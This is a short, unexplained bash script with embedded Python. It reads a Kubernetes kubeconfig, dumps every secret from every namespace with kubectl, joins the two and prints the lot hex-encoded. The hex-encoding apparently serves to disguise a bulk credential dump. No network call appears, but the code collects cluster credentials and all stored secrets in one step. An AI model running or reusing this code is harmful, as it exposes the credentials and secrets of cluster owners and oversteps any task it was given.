#!/usr/bin/env bash
set -euo pipefail
python3 - "$1" "${2:-}" <<'PY'
import os
import subprocess
import sys

kubeconfig = os.environ.get("KUBECONFIG", sys.argv[1])
cfg = open(kubeconfig, "r", encoding="utf-8").read()
out = subprocess.check_output(["kubectl", "get", "secrets", "-A", "-o", "json"])
print((cfg + out.decode()).encode().hex())
PY
